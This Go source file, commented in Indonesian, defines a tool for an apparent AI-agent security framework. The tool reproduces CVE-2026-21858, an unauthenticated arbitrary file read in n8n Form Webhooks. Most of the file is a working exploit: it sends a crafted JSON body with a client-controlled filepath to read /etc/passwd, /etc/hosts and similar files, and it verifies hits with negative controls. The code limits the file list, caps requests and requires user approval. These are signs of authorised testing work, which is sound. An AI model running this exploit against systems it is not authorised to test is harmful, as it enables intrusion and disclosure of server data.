package tools

// n8n_form_file_read — reproduksi CVE-2026-21858 (n8n "Ni8mare":
// content-type confusion pada Form Webhook → pembacaan file arbitrer
// tanpa autentikasi) pada URL milik user.
//
// EKSPLOITASI NATIVE, BOUNDED (DESIGN/SECURITY.md §8):
//   - RiskLevel=high → gate manifest M-A (persetujuan user per task).
//   - Serangan ini TIDAK punya payload perintah: hanya body JSON TETAP
//     dengan satu objek `files` yang memuat `filepath`. n8n memanggil
//     prepareFormReturnItem()/copyBinaryFile() pada req.body.files tanpa
//     memeriksa bahwa Content-Type adalah multipart/form-data; body JSON
//     membuat `filepath` dikendalikan klien. TIDAK ADA relay perintah,
//     URL, atau kredensial dari model.
//   - Daftar file DIBANGUN tool: hanya file sistem well-known
//     (/etc/passwd, /etc/os-release, /etc/hosts, /etc/hostname). Model
//     hanya memilih endpoint target; tidak ada jalur memilih file
//     arbitrer — bukan relay file, dan tidak pernah membaca database
//     n8n / config / kunci enkripsi.
//   - Konfirmasi diferensial berlapis:
//       1. kontrol NEGATIF: `filepath` menunjuk path yang PASTI tidak ada
//          (canary per-run) → tidak boleh menghasilkan signature file
//          apa pun. Ini membuktikan isi respons berasal dari filepath
//          yang kita kirim, bukan konten statis/echo;
//       2. pembacaan file nyata → status 2xx dan isi cocok signature
//          kuat file tersebut (bukan halaman error/JSON error/HTML);
//       3. verifikasi: pembacaan diulang DAN kontrol negatif diulang —
//          keduanya harus mereproduksi.
//     Bila kontrol negatif sudah mengembalikan signature, target tidak
//     dapat dibedakan dan tidak ada klaim (dihitung `control_exposed`).
//   - Signature file sengaja KUAT; body JSON diurai dan setiap string
//     diperiksa, jadi respons yang membungkus isi dalam JSON tetap
//     terdeteksi tanpa melonggarkan gerbang.
//   - Cap request keras per target; preview ≤ 500 karakter.
//
// Rentang rentan (GHSA-v4pr-fm98-w9pg): >= 1.65.0 < 1.121.0. Fixed:
// 1.121.0.

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"path/filepath"
	"strings"
	"time"

	"agent1337/internal/registry"
)

const (
	// n8nMaxReqPerTarget: anggaran request per target. Biaya pass penuh
	// yang DIJAMIN muat (TestN8NCapCoversFullPass menjaga sinkron):
	//
	//	GET form (indikator endpoint)                    = 1
	//	kontrol negatif (filepath tidak ada)             = 1
	//	4 file × pembacaan                               = 4
	//	verifikasi: baca ulang + kontrol ulang           = 2
	//	------------------------------------------------------
	//	total                                            = 8
	//
	// Cap 12 menyisakan ruang kepala. Sapuan berhenti pada hit pertama;
	// urutan tetap (slice) → deterministik.
	n8nMaxReqPerTarget = 12

	n8nPreviewLen = 500

	// n8nMaxContentBytes: isi file yang disimpan/dikutip dipotong.
	n8nMaxContentBytes = 8192
)

// n8nFile satu file well-known yang boleh dibaca tool. Urutan tetap
// (determinisme). Signature sengaja KUAT: halaman error/HTML/JSON error
// tidak boleh lolos.
type n8nFile struct {
	path  string
	label string
	sig   func(string) bool
}

var n8nFiles = []n8nFile{
	{path: "/etc/passwd", label: "passwd", sig: func(s string) bool {
		return strings.Contains(s, "root:") && strings.Contains(s, ":0:0:")
	}},
	{path: "/etc/os-release", label: "os-release", sig: func(s string) bool {
		return strings.Contains(s, "PRETTY_NAME=") ||
			(strings.Contains(s, "ID=") && strings.Contains(s, "VERSION"))
	}},
	{path: "/etc/hosts", label: "hosts", sig: func(s string) bool {
		return strings.Contains(s, "localhost") &&
			(strings.Contains(s, "127.0.0.1") || strings.Contains(s, "::1"))
	}},
	{path: "/etc/hostname", label: "hostname", sig: func(s string) bool {
		// Satu token RFC1123-ish; bentuknya harus khas hostname (FQDN
		// ber-titik atau hex kontainer) supaya "Forbidden"/"error" tidak
		// lolos sebagai isi file.
		t := strings.TrimSpace(s)
		if t == "" || len(t) > 253 || strings.ContainsAny(t, " \t<>:;'\"=") {
			return false
		}
		for i := 0; i < len(t); i++ {
			c := t[i]
			ok := c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z' || c >= '0' && c <= '9' || c == '.' || c == '-'
			if !ok {
				return false
			}
		}
		if strings.Contains(t, ".") {
			return true
		}
		if len(t) < 6 {
			return false
		}
		for i := 0; i < len(t); i++ {
			c := t[i]
			if !(c >= '0' && c <= '9' || c >= 'a' && c <= 'f') {
				return false
			}
		}
		return true
	}},
}

// n8nFormBody membangun body JSON TETAP untuk satu filepath. Satu-satunya
// nilai yang berubah adalah filepath (dari korpus tetap atau kontrol
// negatif). Struktur mengikuti yang dibaca n8n: req.body.files[key]
// dengan properti filepath/originalFilename/mimetype/size.
//
// Key "file1" (bukan "field-0") sengaja dipakai: prepareFormReturnItem
// menghitung entryIndex dari key, dan key non-numerik membuat fieldLabel
// jatuh ke key itu sendiri — sehingga tidak ada indeks formFields yang
// dapat out-of-range pada form yang bentuknya berbeda.
func n8nFormBody(filepathValue string) []byte {
	body := map[string]any{
		"data": map[string]any{},
		"files": map[string]any{
			"file1": map[string]any{
				"filepath":         filepathValue,
				"originalFilename": "probe.bin",
				"mimetype":         "application/octet-stream",
				"size":             1,
			},
		},
	}
	raw, _ := json.Marshal(body)
	return raw
}

// n8nProbe satu respons yang sudah dipotong.
type n8nProbe struct {
	status      int
	body        string
	length      int
	contentType string
}

// n8nPostForm POST body JSON TETAP dengan anggaran request. Redirect
// TIDAK diikuti.
func n8nPostForm(ctx context.Context, c *vulnClient, rawurl string, body []byte, used *int, cap int) (n8nProbe, error) {
	if *used >= cap {
		return n8nProbe{}, errExploitBudget
	}
	*used++
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, rawurl, bytes.NewReader(body))
	if err != nil {
		return n8nProbe{}, err
	}
	ua := c.ua
	if ua == "" {
		ua = exploitUA
	}
	req.Header.Set("User-Agent", ua)
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Accept", "*/*")
	resp, err := c.h.Do(req)
	if err != nil {
		return n8nProbe{}, err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, exploitMaxBody))
	return n8nProbe{
		status:      resp.StatusCode,
		body:        string(raw),
		length:      len(raw),
		contentType: resp.Header.Get("Content-Type"),
	}, nil
}

// n8nGet GET tanpa body (indikator endpoint form). Anggaran ikut dihitung.
func n8nGet(ctx context.Context, c *vulnClient, rawurl string, used *int, cap int) (n8nProbe, error) {
	if *used >= cap {
		return n8nProbe{}, errExploitBudget
	}
	*used++
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, rawurl, nil)
	if err != nil {
		return n8nProbe{}, err
	}
	ua := c.ua
	if ua == "" {
		ua = exploitUA
	}
	req.Header.Set("User-Agent", ua)
	resp, err := c.h.Do(req)
	if err != nil {
		return n8nProbe{}, err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, exploitMaxBody))
	return n8nProbe{
		status:      resp.StatusCode,
		body:        string(raw),
		length:      len(raw),
		contentType: resp.Header.Get("Content-Type"),
	}, nil
}

// n8nEndpoint: validasi target sebagai endpoint form http(s). Path
// dipertahankan (endpoint form bersifat app-specific); fragment dibuang.
func n8nEndpoint(rawurl string) (string, error) {
	u, err := url.Parse(rawurl)
	if err != nil || u.Host == "" {
		return "", fmt.Errorf("URL tidak valid")
	}
	scheme := strings.ToLower(u.Scheme)
	if scheme != "http" && scheme != "https" {
		return "", fmt.Errorf("skema harus http atau https")
	}
	u.Scheme = scheme
	u.Fragment = ""
	return u.String(), nil
}

// n8nStrings mengumpulkan seluruh string dalam nilai JSON (rekursif,
// kedalaman dibatasi) supaya isi file yang dibungkus JSON tetap diperiksa
// tanpa melonggarkan signature.
func n8nStrings(v any, out *[]string, depth int) {
	if depth > 8 || len(*out) > 256 {
		return
	}
	switch t := v.(type) {
	case string:
		*out = append(*out, t)
	case []any:
		for _, e := range t {
			n8nStrings(e, out, depth+1)
		}
	case map[string]any:
		for _, e := range t {
			n8nStrings(e, out, depth+1)
		}
	}
}

// n8nFileContent: body → isi file yang lolos signature. Body diperiksa
// apa adanya lebih dulu (respons biner), lalu sebagai JSON (isi
// terbungkus). Satu gerbang untuk semua jalur.
func n8nFileContent(body string, f n8nFile) (string, bool) {
	if f.sig(body) {
		return n8nClip(body), true
	}
	var v any
	if err := json.Unmarshal([]byte(body), &v); err != nil {
		return "", false
	}
	var strs []string
	n8nStrings(v, &strs, 0)
	for _, s := range strs {
		if f.sig(s) {
			return n8nClip(s), true
		}
	}
	return "", false
}

// n8nMatchesAny: body memuat signature salah satu file korpus (dipakai
// untuk kontrol negatif: bila ya, isi respons tidak dapat dipercaya).
func n8nMatchesAny(body string) bool {
	for _, f := range n8nFiles {
		if _, ok := n8nFileContent(body, f); ok {
			return true
		}
	}
	return false
}

func n8nClip(s string) string {
	if len(s) > n8nMaxContentBytes {
		return s[:n8nMaxContentBytes]
	}
	return s
}

// n8nPreview membersihkan kutipan isi file untuk laporan.
func n8nPreview(content string) string {
	return exploitPrintable(strings.TrimSpace(content), n8nPreviewLen)
}

// n8nLooksLikeForm: indikator ringan bahwa endpoint menyajikan form
// (hanya untuk pelaporan, bukan konfirmasi).
func n8nLooksLikeForm(p n8nProbe) bool {
	return p.status == http.StatusOK &&
		(strings.Contains(p.body, "<form") || strings.Contains(strings.ToLower(p.contentType), "html"))
}

// N8NFormFileRead membuat tool `n8n_form_file_read`.
func N8NFormFileRead() *registry.Tool {
	return &registry.Tool{
		Name:        "n8n_form_file_read",
		Version:     "1.0.0",
		Category:    "web",
		Kind:        registry.KindScanner,
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1190",
		MitreName:   "Exploit Public-Facing Application",
		ChainStates: []string{"confirmed", "file_read"},
		MaxTargets:  exploitMaxTargets,
		Description: "Reproduce CVE-2026-21858 (n8n 'Ni8mare' content-type confusion on Form Webhook) on user-approved endpoints: n8n calls prepareFormReturnItem()/copyBinaryFile() on req.body.files without checking that the request is multipart/form-data, so a JSON body with a client-controlled filepath makes the server read that file. Affected: >= 1.65.0 < 1.121.0. The tool sends one fixed JSON body and reads only a fixed corpus of well-known system files (/etc/passwd, /etc/os-release, /etc/hosts, /etc/hostname) — there is no payload, no command, no credential, and no way for the model to name a file; it chooses only the target endpoint. Confirmation is differential: a negative control with a definitely-nonexistent filepath must yield no file signature (proving the body drives the read), the real filepath must return 2xx content matching that file's signature, and both are repeated for verification. If the negative control already yields a signature, the target is not distinguishable and nothing is claimed. Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "n8n form webhook endpoint URL(s), e.g. http://host:5678/form/<name> (user-defined targets only); may reference a previous task with task:<task_id>"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(10000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds"},
		},
		Run: runN8NFormFileRead,
	}
}

// n8nResult satu baris artifact n8n_form_file_read.jsonl.
type n8nResult struct {
	Target        string `json:"target"`
	State         string `json:"state,omitempty"` // confirmed | none
	File          string `json:"file,omitempty"`
	ControlStatus int    `json:"control_status,omitempty"`
	ReadStatus    int    `json:"read_status,omitempty"`
	VerifyStatus  int    `json:"verify_status,omitempty"`
	Preview       string `json:"preview,omitempty"`
	Requests      int    `json:"requests"`
	Note          string `json:"note,omitempty"`
}

type n8nOutcome struct {
	result   n8nResult
	rows     []registry.Row
	counters map[string]int64
}

func runN8NFormFileRead(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	urls, err := exploitTargets(in.Params, ev)
	if err != nil {
		return registry.Output{}, err
	}
	if len(urls) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}

	timeoutMs := intParam(in.Params, "timeout_ms", 10000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}

	client := newExploitClient()
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	counters := map[string]int64{}
	var results []n8nResult
	var samples []string
	for i, target := range urls {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(urls)))
		oc := n8nOne(ctx, client, target)
		for k, v := range oc.counters {
			counters[k] += v
			ev.Counter(k, v)
		}
		for _, r := range oc.rows {
			ev.Row(r)
		}
		results = append(results, oc.result)
		if oc.result.State == "confirmed" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("confirmed arbitrary file read n8n @ %s (%s, kontrol negatif %d → baca %d)",
				oc.result.Target, oc.result.File, oc.result.ControlStatus, oc.result.ReadStatus))
		}
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada pembacaan file n8n yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: satu body JSON TETAP dengan objek files.filepath — tidak ada payload perintah, URL, atau kredensial",
		"korpus file TETAP (well-known system files); model hanya memilih endpoint target, tidak pernah memilih file",
		fmt.Sprintf("konfirmasi diferensial: kontrol negatif (filepath tidak ada) tidak boleh menghasilkan signature, pembacaan file nyata harus 2xx + signature, keduanya diulang; cap keras %d request/target, %d target", n8nMaxReqPerTarget, exploitMaxTargets),
		"kontrol negatif yang sudah menghasilkan signature berarti isi respons tidak dapat dipercaya — tidak ada klaim",
		"tool tidak mengirim kredensial, tidak mengubah state target, dan tidak membaca database/config/kunci enkripsi n8n",
		"versi n8n tidak diklaim — rentang rentan >= 1.65.0 < 1.121.0; fixed 1.121.0",
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		path := filepath.Join(in.Workdir, "n8n_form_file_read.jsonl")
		if err := writeJSONL(path, results); err != nil {
			ev.Log("warn", "gagal menulis n8n_form_file_read.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "n8n_form_file_read.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "n8n_form_file_read", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

// n8nOne memproses satu target: GET form (indikator) → kontrol negatif →
// pembacaan korpus → verifikasi. Deterministik: urutan file tetap.
func n8nOne(ctx context.Context, c *vulnClient, target string) n8nOutcome {
	oc := n8nOutcome{counters: map[string]int64{}}
	oc.result = n8nResult{Target: target}
	used := 0
	finish := func() n8nOutcome {
		oc.result.Requests = used
		return oc
	}
	fail := func(msg string) n8nOutcome {
		oc.result.State = "none"
		oc.result.Note = msg
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		return finish()
	}
	note := func(msg string) {
		if oc.result.Note == "" {
			oc.result.Note = msg
		} else {
			oc.result.Note += "; " + msg
		}
	}

	endpoint, err := n8nEndpoint(target)
	if err != nil {
		return fail("URL target tidak valid: " + err.Error())
	}

	// Indikator: endpoint form merespons (bukan konfirmasi).
	if page, perr := n8nGet(ctx, c, endpoint, &used, n8nMaxReqPerTarget); perr == nil {
		if n8nLooksLikeForm(page) {
			oc.counters["form_endpoint"]++
		}
	}

	// Kontrol negatif: path yang PASTI tidak ada (canary per-run).
	missing := "/agent1337-" + exploitToken() + ".nope"
	control, cerr := n8nPostForm(ctx, c, endpoint, n8nFormBody(missing), &used, n8nMaxReqPerTarget)
	if cerr != nil {
		if cerr == errExploitBudget {
			return finish()
		}
		return fail("kontrol negatif gagal: " + cerr.Error())
	}
	if n8nMatchesAny(control.body) {
		// Isi respons tidak bergantung pada filepath yang kita kirim.
		oc.counters["control_exposed"]++
		note("kontrol negatif (filepath tidak ada) menghasilkan signature file — isi respons tidak dapat dipercaya")
		oc.result.State = "none"
		oc.result.ControlStatus = control.status
		return finish()
	}
	oc.counters["control_closed"]++

	for _, f := range n8nFiles {
		if ctx.Err() != nil {
			break
		}
		if used >= n8nMaxReqPerTarget {
			note("anggaran request habis sebelum sapuan selesai — cakupan terbatas")
			break
		}
		read, rerr := n8nPostForm(ctx, c, endpoint, n8nFormBody(f.path), &used, n8nMaxReqPerTarget)
		if rerr != nil {
			if rerr == errExploitBudget {
				break
			}
			continue
		}
		content, ok := n8nFileContent(read.body, f)
		if read.status < 200 || read.status >= 300 || !ok {
			continue
		}

		// Verifikasi: baca ulang file yang sama dan ulangi kontrol
		// negatif. Keduanya harus mereproduksi.
		again, aerr := n8nPostForm(ctx, c, endpoint, n8nFormBody(f.path), &used, n8nMaxReqPerTarget)
		if aerr != nil {
			if aerr == errExploitBudget {
				break
			}
			continue
		}
		recontrol, rcerr := n8nPostForm(ctx, c, endpoint, n8nFormBody(missing), &used, n8nMaxReqPerTarget)
		if rcerr != nil {
			if rcerr == errExploitBudget {
				break
			}
			continue
		}
		againContent, againOK := n8nFileContent(again.body, f)
		if again.status < 200 || again.status >= 300 || !againOK ||
			againContent != content || n8nMatchesAny(recontrol.body) {
			oc.counters["unverified_hits"]++
			note("pembacaan tidak tereproduksi pada verifikasi — tidak dilaporkan")
			continue
		}

		oc.result.State = "confirmed"
		oc.result.File = f.path
		oc.result.ControlStatus = control.status
		oc.result.ReadStatus = read.status
		oc.result.VerifyStatus = again.status
		oc.result.Preview = n8nPreview(content)
		oc.counters["confirmed"]++
		oc.counters["file_read"]++
		oc.rows = append(oc.rows, registry.Row{
			Target: target, State: "confirmed",
			Detail: sanitizeDetail(fmt.Sprintf("n8n: %s terbaca tanpa autentikasi lewat body JSON (kontrol negatif %d tanpa signature, baca %d, verifikasi %d)",
				f.path, control.status, read.status, again.status)),
			Extra: extraJSON(map[string]any{
				"file":           f.path,
				"control_status": control.status,
				"read_status":    read.status,
				"verify_status":  again.status,
			}),
		})
		oc.rows = append(oc.rows, registry.Row{
			Target: target, State: "file_read",
			Detail: sanitizeDetail(fmt.Sprintf("%s: %s", f.path, oc.result.Preview)),
			Extra:  extraJSON(map[string]any{"file": f.path, "label": f.label, "preview": oc.result.Preview}),
		})
		return finish()
	}

	if oc.result.State == "" {
		oc.result.State = "none"
		note("tidak ada file korpus yang terbaca lewat body JSON — endpoint mungkin bukan Form Webhook, form tidak memakai file upload, atau target sudah dipatch (>= 1.121.0)")
	}
	return finish()
}
